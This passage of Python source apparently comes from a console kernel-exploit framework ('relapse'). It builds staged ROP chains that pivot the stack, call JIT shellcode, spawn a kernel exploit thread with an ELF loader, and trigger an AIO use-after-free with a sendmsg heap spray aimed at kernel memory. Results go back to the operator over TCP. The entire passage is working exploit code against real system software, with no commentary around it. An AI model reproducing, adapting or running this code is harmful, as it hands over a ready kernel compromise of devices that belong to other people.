        # Write rwpipe and rwpair arrays
        r.pop_rax(rwpipe0 | (rwpipe1 << 32))
        r.pop_rdi(rwpipe_buf); r.store()
        r.pop_rax(rw0 | (rw1 << 32))
        r.pop_rdi(rwpair_buf); r.store()
        r.pop_rax(0)
        r.pop_rdi(payloadout); r.store()

        # sys_dynlib_dlsym — SDK CRT uses this to resolve all syscall wrappers.
        # If dlsym_addr is provided, use our JIT stub that copies name strings
        # to the stack (bypasses copyin-from-JIT block). Otherwise raw dlsym.
        r.pop_rax(dlsym_addr if dlsym_addr else r._lk('kernel_dlsym'))
        r.pop_rdi(args_buf + 0x00); r.store()
        r.pop_rax(rwpipe_buf)
        r.pop_rdi(args_buf + 0x08); r.store()
        r.pop_rax(rwpair_buf)
        r.pop_rdi(args_buf + 0x10); r.store()
        r.pop_rax(pipe_f_data)
        r.pop_rdi(args_buf + 0x18); r.store()
        r.pop_rax(kernel_data_base)
        r.pop_rdi(args_buf + 0x20); r.store()
        r.pop_rax(payloadout)
        r.pop_rdi(args_buf + 0x28); r.store()

        # Trampoline on SCRATCH stack
        r.pop_rax(args_buf)
        r.pop_rdi(NST + 0x00); r.store()
        r.pop_rax(entry)
        r.pop_rdi(NST + 0x08); r.store()
        r.pop_rax(r._lc(LC_POP_RDI))
        r.pop_rdi(NST + 0x10); r.store()
        r.pop_rax(PIVOT_RET)
        r.pop_rdi(NST + 0x18); r.store()
        r.pop_rax(r._lc(LC_PIVOT))
        r.pop_rdi(NST + 0x20); r.store()

        # Forward pivot frame
        r.pop_rax(NST)
        r.pop_rdi(PIVOT_FWD + 0x38); r.store()

        # Return pivot frame (patched below)
        cont_slot = r.pos() + 8
        r.pop_rax(0)
        r.pop_rdi(PIVOT_RET + 0x38); r.store()

        # Pivot!
        r.align()
        r.pop_rdi(PIVOT_FWD)
        r.pivot()

        # Chain continuation
        chain_cont = r.pos()
        r.qw(result_addr)
        r.qw(r._lc(LC_STORE))

        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result_addr)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                       conn_fd_loc=self.CONN_FD_LOC)

        r.set(cont_slot, r.addr(chain_cont))
        return r.build(auto_ending=False)

    def stage_call_shellcode(self, entry, args_addr, result_offset=0x30,
                              result_size=0x30, stack_top=0):
        """Call a JIT shellcode function: entry(args_addr).
        Uses pivot for clean call/return. Sends result_size bytes from
        args_addr + result_offset after the call completes."""
        print(f'[relapse] Stage: call_shellcode (entry=0x{entry:x})')
        r = self._new_rop()
        self._diag_marker(r, b'S:CALL_S')
        LC_POP_RDI = r.fw.lc['pop_rdi']
        LC_PIVOT = r.fw.lc['pivot']
        LC_STORE = r.fw.lc['store']
        S = self.SCRATCH
        result_addr = S + 0x1F00
        PIVOT_FWD = S + 0x1C00
        PIVOT_RET = S + 0x1C40
        NST = (stack_top - 0x100) if stack_top else (S + 0x1B00)
        NST = (NST & ~0xF) | 8

        r.pop_rax(args_addr)
        r.pop_rdi(NST + 0x00); r.store()
        r.pop_rax(entry)
        r.pop_rdi(NST + 0x08); r.store()
        r.pop_rax(r._lc(LC_POP_RDI))
        r.pop_rdi(NST + 0x10); r.store()
        r.pop_rax(PIVOT_RET)
        r.pop_rdi(NST + 0x18); r.store()
        r.pop_rax(r._lc(LC_PIVOT))
        r.pop_rdi(NST + 0x20); r.store()

        r.pop_rax(NST)
        r.pop_rdi(PIVOT_FWD + 0x38); r.store()

        cont_slot = r.pos() + 8
        r.pop_rax(0)
        r.pop_rdi(PIVOT_RET + 0x38); r.store()

        r.align()
        r.pop_rdi(PIVOT_FWD)
        r.pivot()

        chain_cont = r.pos()
        r.qw(result_addr)
        r.qw(r._lc(LC_STORE))

        buf_slot = r.tcp_send(result_size)
        r.set(buf_slot, args_addr + result_offset)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                       conn_fd_loc=self.CONN_FD_LOC)

        r.set(cont_slot, r.addr(chain_cont))
        return r.build(auto_ending=False)

    def stage_kexp_spawn(self, entry, master_rd, master_wr,
                          victim_rd, victim_wr, allproc_addr,
                          elfldr_addr, elfldr_size):
        """Build kexp_args, call pthread_create to spawn kexp.bin on its own
        thread. Returns 16B: [create_rv(4), pad(4), pthread_handle(8)]."""
        print(f'[relapse] Stage: kexp_spawn (entry=0x{entry:x})')
        r = self._new_rop()
        self._diag_marker(r, b'S:KEXP_S')
        N_PLT_PTHREAD_CREATE = r.fw.sn['plt_pthread_create']
        S = self.SCRATCH
        args_buf = S + 0x1D20
        pthread_out = S + 0x1E00
        result = S + 0x1F00

        # kexp_args layout (wobkot):
        #   +0x00: master_pipe[0] (int32, rd)
        #   +0x04: master_pipe[1] (int32, wr)
        #   +0x08: victim_pipe[0] (int32, rd)
        #   +0x0c: victim_pipe[1] (int32, wr)
        #   +0x10: allproc         (uint64)
        #   +0x18: elfldr_addr     (uint64)
        #   +0x20: elfldr_size     (uint64)
        r.pop_rax(master_rd | (master_wr << 32))
        r.pop_rdi(args_buf + 0x00); r.store()
        r.pop_rax(victim_rd | (victim_wr << 32))
        r.pop_rdi(args_buf + 0x08); r.store()
        r.pop_rax(allproc_addr)
        r.pop_rdi(args_buf + 0x10); r.store()
        r.pop_rax(elfldr_addr)
        r.pop_rdi(args_buf + 0x18); r.store()
        r.pop_rax(elfldr_size)
        r.pop_rdi(args_buf + 0x20); r.store()

        # Zero pthread_out
        r.pop_rax(0)
        r.pop_rdi(pthread_out); r.store()
        r.pop_rdi(pthread_out + 8); r.store()

        # scePthreadCreate(&pthread_out, NULL, entry, args_buf, NULL)
        r.align()
        r.set_r8(0)
        r.pop_rdi(pthread_out)
        r.pop_rdx(entry)
        r.pop_rsi(0)
        r.pop_rcx(args_buf)
        r.qw(self.N + N_PLT_PTHREAD_CREATE)

        # Save create rv
        r.pop_rdi(result); r.store()

        # Send: create_rv(4) + pad(4) + pthread_handle(8)
        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result)
        buf_slot2 = r.tcp_send(8)
        r.set(buf_slot2, pthread_out)

        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                       conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_kexp_join(self, pthread_handle):
        """Call pthread_join on the kexp thread. Returns 8B: [join_rv(8)]."""
        print(f'[relapse] Stage: kexp_join (handle=0x{pthread_handle:x})')
        r = self._new_rop()
        self._diag_marker(r, b'S:KEXP_J')
        N_PLT_PTHREAD_JOIN = r.fw.sn['plt_pthread_join']
        S = self.SCRATCH
        ret_buf = S + 0x1E00
        result = S + 0x1F00

        # Zero ret_buf
        r.pop_rax(0)
        r.pop_rdi(ret_buf); r.store()
        r.pop_rdi(ret_buf + 8); r.store()

        # pthread_join(pthread_handle, &ret_buf)
        r.align()
        r.pop_rdi(pthread_handle)
        r.pop_rsi(ret_buf)
        r.qw(self.N + N_PLT_PTHREAD_JOIN)

        # Save join rv
        r.pop_rdi(result); r.store()

        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                       conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_done(self, msg='RELAPSE DONE', halt=False):
        """Send notification + TCP ack, close TCP, then park or exit.
        halt=False: exit thread cleanly (frees thread back to system).
        halt=True:  park thread forever (safer if exit crashes)."""
        r = self._new_rop()
        self._diag_marker(r, b'S:DONE__')
        S = self.SCRATCH
        LOAD = r._lc(r.fw.lc['load_rdi'])

        r.align()
        m0 = r.pos() + 8
        r.pop_rdi(0)
        r.call_n(r.fw.sn['sendnotif'])

        r.pop_rax(0x444F4E45)  # 'DONE'
        r.pop_rdi(S + 0x1F00); r.store()
        buf_slot = r.tcp_send(4)
        r.set(buf_slot, S + 0x1F00)

        r.pop_rdi(self.CONN_FD_LOC)
        r.qw(LOAD)
        close_slot = r.pos() + 8
        r.pop_rdi(0); r.store()
        r.align()
        r.set(close_slot, r.addr(r.pos() + 8))
        r.pop_rdi(0)
        r.call_lk('close')

        r.repair_net_state()

        if halt:
            r.halt()
        else:
            r.exit_thread()

        msg_off = r.place(msg.encode() + b'\x00')
        r.set(m0, r.addr(msg_off))
        return r.build(auto_ending=False)

    def stage_diag(self, test_name='ping'):
        print(f'[relapse] Stage: diag ({test_name})')
        r = self._new_rop()
        self._diag_marker(r, b'S:DIAG__')
        S = self.SCRATCH
        result_buf = S + 0x1F00
        r.phase0()
        r.nop()
        diag_msg_slot = r.pos() + 8
        r.pop_rdi(0); r.call_n(r.fw.sn['sendnotif'])
        if test_name == 'ping':
            r.pop_rax(0xDEAD0001)
            r.pop_rdi(result_buf); r.store()
            r.pop_rax(0xCAFE0001)
            r.pop_rdi(result_buf + 4); r.store()
        elif test_name == 'socketpair':
            pair_addr = S + 0x100
            r.align()
            r.pop_rdi(AF_UNIX); r.pop_rdx(0)
            r.pop_rsi(SOCK_STREAM); r.pop_rcx(pair_addr)
            r.call_lk('socketpair')
            r.pop_rdi(result_buf); r.store()
            r.pop_rdi(pair_addr)
            r.qw(r._lc(r.fw.lc['load_rdi']))
            r.pop_rdi(result_buf + 4); r.store()
        elif test_name == 'aio_submit':
            pair_addr = S + 0x100
            req_buf = S + 0x200
            sink_buf = S + 0x300
            id_out = S + 0x400
            r.align()
            r.pop_rdi(AF_UNIX); r.pop_rdx(0)
            r.pop_rsi(SOCK_STREAM); r.pop_rcx(pair_addr)
            r.call_lk('socketpair')
            r.pop_rax(0)
            r.pop_rdi(req_buf); r.store()
            r.pop_rax(1)
            r.pop_rdi(req_buf + 0x08); r.store()
            r.pop_rax(sink_buf)
            r.pop_rdi(req_buf + 0x10); r.store()
            r.pop_rax(0)
            r.pop_rdi(req_buf + 0x18); r.store()
            r.pop_rdi(pair_addr)
            r.qw(r._lc(r.fw.lc['load_rdi']))
            r.pop_rdi(req_buf + 0x20); r.store()
            r.align()
            r.pop_rdi(req_buf); r.pop_rdx(3)
            r.pop_rsi(1); r.pop_rcx(id_out)
            r.call_lk('aio_submit_read')
            r.pop_rdi(result_buf); r.store()
            r.pop_rdi(id_out)
            r.qw(r._lc(r.fw.lc['load_rdi']))
            r.pop_rdi(result_buf + 4); r.store()
        elif test_name == 'aio_poll':
            pair_addr = S + 0x100
            req_buf = S + 0x200
            sink_buf = S + 0x300
            id_out = S + 0x400
            states_buf = S + 0x410
            r.align()
            r.pop_rdi(AF_UNIX); r.pop_rdx(0)
            r.pop_rsi(SOCK_STREAM); r.pop_rcx(pair_addr)
            r.call_lk('socketpair')
            r.pop_rax(0)
            r.pop_rdi(req_buf); r.store()
            r.pop_rax(1)
            r.pop_rdi(req_buf + 0x08); r.store()
            r.pop_rax(sink_buf)
            r.pop_rdi(req_buf + 0x10); r.store()
            r.pop_rax(0)
            r.pop_rdi(req_buf + 0x18); r.store()
            r.pop_rdi(pair_addr)
            r.qw(r._lc(r.fw.lc['load_rdi']))
            r.pop_rdi(req_buf + 0x20); r.store()
            r.align()
            r.pop_rdi(req_buf); r.pop_rdx(3)
            r.pop_rsi(1); r.pop_rcx(id_out)
            r.call_lk('aio_submit_read')
            r.sleep(200000)
            r.align()
            r.pop_rdi(id_out); r.pop_rdx(states_buf)
            r.pop_rsi(1)
            r.call_lk('aio_multi_poll')
            r.pop_rdi(states_buf)
            r.qw(r._lc(r.fw.lc['load_rdi']))
            r.pop_rdi(result_buf); r.store()
            r.pop_rdi(id_out)
            r.qw(r._lc(r.fw.lc['load_rdi']))
            r.pop_rdi(result_buf + 4); r.store()
        elif test_name == 'setup_mini':
            n = 2
            for i in range(n):
                self._emit_socketpair_aio(
                    r,
                    pair_addr=S + 0x100 + i * 8,
                    req_buf=S + 0x200,
                    sink_buf=S + 0x300,
                    id_out=S + 0x400 + i * 4)
            r.sleep(200000)
            r.align()
            r.pop_rdi(S + 0x400); r.pop_rdx(S + 0x410)
            r.pop_rsi(n)
            r.call_lk('aio_multi_poll')
            r.pop_rdi(S + 0x410)
            r.qw(r._lc(r.fw.lc['load_rdi']))
            r.pop_rdi(result_buf); r.store()
            r.pop_rdi(S + 0x400)
            r.qw(r._lc(r.fw.lc['load_rdi']))
            r.pop_rdi(result_buf + 4); r.store()
        elif test_name == 'getpid':
            r.call_lk('getpid')
            r.pop_rdi(result_buf + 4); r.store()
            r.pop_rax(0)
            r.pop_rdi(result_buf); r.store()
        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result_buf)
        r.sleep(100000)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        diag_msg_off = r.place(f'DIAG:{test_name}\x00'.encode())
        r.set(diag_msg_slot, r.addr(diag_msg_off))
        return r.build(auto_ending=False)

    # ── Wobkot-style UAF stages ──────────────────────────────────────
    # These implement the deterministic timeout-based UAF from wobkot's
    # relapse.js, replacing the race-based approach that fails on 6.02.

    def stage_wobkot_submit(self, num_reqs):
        """Submit one AIO_CMD_READ|AIO_CMD_MULTI request with num_reqs entries.
        All entries have fd=-1, nbyte=0.
        Returns num_reqs*4 bytes: all sub-request IDs."""
        print(f'[relapse] Stage: wobkot_submit (num_reqs={num_reqs})')
        r = self._new_rop()
        self._diag_marker(r, b'S:WKSUB_')
        S = self.SCRATCH

        req_buf = S + 0xC00
        ids_out = S + 0x1F00  # num_reqs * 4 bytes of IDs

        for i in range(num_reqs):
            base = req_buf + i * 0x28
            r.pop_rax(0)
            r.pop_rdi(base + 0x00); r.store()  # offset
            r.pop_rdi(base + 0x08); r.store()  # nbyte
            r.pop_rdi(base + 0x10); r.store()  # buf
            r.pop_rdi(base + 0x18); r.store()  # result
            r.pop_rax(0xFFFFFFFF)
            r.pop_rdi(base + 0x20); r.store()  # fd = -1

        # aio_submit_cmd(cmd, reqs, num_reqs, priority, ids_out)
        # R8 = ids_out
        r.align()
        r.set_r8(ids_out)
        r.pop_rax(0x29D)  # SYS_aio_submit_cmd
        r.set_args(0x1001, req_buf, num_reqs, 3)  # READ|MULTI, priority=HIGH
        r.qw(r._lk('clean_syscall'))

        buf_slot = r.tcp_send(num_reqs * 4)
        r.set(buf_slot, ids_out)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                      conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_wobkot_poll(self, all_ids_data, count):
        """Poll AIO request states. Returns count*4 bytes of states."""
        print(f'[relapse] Stage: wobkot_poll ({count} ids)')
        r = self._new_rop()
        self._diag_marker(r, b'S:WKPOLL')
        S = self.SCRATCH
        ids_buf = S + 0x1200
        states_buf = S + 0x1400

        for i in range(count):
            gid = struct.unpack_from('<I', all_ids_data, i * 4)[0]
            r.pop_rax(gid)
            r.pop_rdi(ids_buf + i * 4); r.store()

        r.align()
        r.pop_rdi(ids_buf)
        r.pop_rdx(states_buf)
        r.pop_rsi(count)
        r.call_lk('aio_multi_poll')

        st_slot = r.tcp_send(count * 4)
        r.set(st_slot, states_buf)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                      conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_wobkot_uaf_all(self, all_ids_data, count,
                              targets, mutex_kaddr, num_reqs,
                              spray_count=48):
        """Combined: aio_multi_wait UAF + all spray+cancel in ONE chain.
        Eliminates network round-trips between UAF and spray.
        Returns (4 + len(targets)*4) bytes: [wait_rv, cancel_rv0, ...]"""
        print(f'[relapse] Stage: wobkot_uaf_all '
              f'({count} ids, {len(targets)} targets, spray={spray_count})')
        r = self._new_rop()
        self._diag_marker(r, b'S:WKALL_')
        S = self.SCRATCH

        ids_buf      = S + 0x1200
        states_buf   = S + 0x1400
        timeout_buf  = S + 0x1F00
        result_base  = S + 0x1F10
        id_buf       = S + 0x1E00
        iov_buf      = S + 0xE00
        msghdr_buf   = S + 0xD10

        # ── Part 1: aio_multi_wait with timeout=1 → UAF ──

        for i in range(count):
            gid = struct.unpack_from('<I', all_ids_data, i * 4)[0]
            r.pop_rax(gid)
            r.pop_rdi(ids_buf + i * 4); r.store()

        r.pop_rax(1)
        r.pop_rdi(timeout_buf); r.store()
        r.pop_rax(0)
        r.pop_rdi(timeout_buf + 8); r.store()

        r.aio_multi_wait_mode0(ids_buf, count, states_buf, timeout_buf)
        r.pop_rdi(result_base); r.store()          # save wait_rv

        # ── Part 2: zero iov + build msghdr (once) ──

        waiter_size = num_reqs * 0x38
        iov_count = (waiter_size + 15) // 16       # 21 for num_reqs=6

        r.pop_rax(0)
        for off in range(0, iov_count * 16, 8):
            r.pop_rdi(iov_buf + off); r.store()

        r.pop_rax(mutex_kaddr)
        r.pop_rdi(iov_buf + 0x10); r.store()       # iov[1].iov_base = mutex

        r.pop_rax(0)
        r.pop_rdi(msghdr_buf + 0x00); r.store()    # msg_name
        r.pop_rdi(msghdr_buf + 0x08); r.store()    # msg_namelen
        r.pop_rax(iov_buf)
        r.pop_rdi(msghdr_buf + 0x10); r.store()    # msg_iov
        r.pop_rax(iov_count)
        r.pop_rdi(msghdr_buf + 0x18); r.store()    # msg_iovlen
        r.pop_rax(0)
        r.pop_rdi(msghdr_buf + 0x20); r.store()    # msg_control
        r.pop_rdi(msghdr_buf + 0x28); r.store()    # msg_controllen+flags

        # ── Part 3: for each target → set iov[0], spray, cancel ──

        SYS_SENDMSG = 0x1C
        all_ids = [struct.unpack_from('<I', all_ids_data, i * 4)[0]
                   for i in range(count)]

        for ti, target in enumerate(targets):
            cancel_id = all_ids[ti + 1]             # skip first entry

            r.pop_rax(target)
            r.pop_rdi(iov_buf + 0x00); r.store()   # iov[0].iov_base = target

            r.pop_rax(cancel_id)
            r.pop_rdi(id_buf); r.store()

            for _ in range(spray_count):
                r.align()
                r.pop_rax(SYS_SENDMSG)
                r.set_args(0, msghdr_buf, 0)
                r.qw(r._lk('clean_syscall'))

            r.align()
            r.pop_rdi(id_buf)
            r.pop_rdx(states_buf)
            r.pop_rsi(1)
            r.call_lk('aio_multi_cancel')
            r.pop_rdi(result_base + 4 + ti * 4); r.store()

        # ── Send all results ──

        total_sz = 4 + len(targets) * 4
        rv_slot = r.tcp_send(total_sz)
        r.set(rv_slot, result_base)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                      conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

